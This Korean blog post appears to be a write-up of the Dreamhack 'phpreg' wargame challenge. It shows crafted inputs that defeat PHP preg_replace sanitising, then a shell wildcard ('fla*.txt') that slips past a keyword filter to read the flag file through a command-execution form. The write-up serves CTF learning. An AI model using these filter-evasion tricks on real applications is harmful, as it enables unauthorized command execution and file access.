---
title: "Dreamhack phpreg"
category: "ctf-wargame"
date: "2026-01-06"
summary: "preg_replace가 지운 뒤의 값이 정답과 같아지도록 닉네임과 비밀번호를 만들고, fla*.txt 와일드카드로 flag 필터를 피했다."
tags: ["Wargame","Dreamhack","웹 보안","정규표현식","PHP"]
status: "published"
---

닉네임과 비밀번호를 넣으면 2단계로 넘어가 명령을 실행할 수 있는 문제다. 정답 값은 소스에 그대로 있다.

```php
if ($name === "dnyang0310" && $pw === "d4y0r50ng+1+13")
```

그런데 이 값을 그대로 넣을 수 없다. 비교하기 전에 입력을 바꾸기 때문이다.

```php
if (preg_match("/[a-zA-Z]/", $input_pw)) {
  echo "alphabet in the pw :(";
}
else{
  $name = preg_replace("/nyang/i", "", $input_name);
  $pw = preg_replace("/\d*\@\d{2,3}(31)+[^0-8\"]\!/", "d4y0r50ng", $input_pw);
```

닉네임은 nyang이 지워지고, 비밀번호는 알파벳이 하나라도 있으면 막힌다.

## 1단계

닉네임은 nyang 사이에 nyang을 하나 더 끼워 넣었다. 가운데 nyang이 지워지면 dnyang0310이 남는다.

```txt
dnynyangang0310
```

비밀번호는 정규식에 맞는 부분이 d4y0r50ng로 바뀐다. 숫자, @, 숫자 2~3개, 31, 0~8이 아닌 문자 하나, ! 순서로 만들고 뒤에 +1+13을 붙였다. 알파벳은 하나도 없다.

```txt
0@00319!+1+13
```

`0@00319!`가 d4y0r50ng로 바뀌어서 d4y0r50ng+1+13이 됐다.

## 2단계

명령 입력창이 나왔다. 처음에 `cat ../dream/flag.txt`를 넣었더니 Error!가 떴다. 명령에 flag라는 글자가 있으면 막는다.

```php
else if (preg_match("/flag/i", $cmd)) {
  echo "<pre>Error!</pre>";
}
```

파일 이름을 와일드카드로 바꿨다.

```txt
cat ../dream/fla*.txt
```

flag라는 글자가 명령에 없으니 필터를 통과했고, 셸이 `fla*.txt`를 flag.txt로 풀어서 플래그가 나왔다.
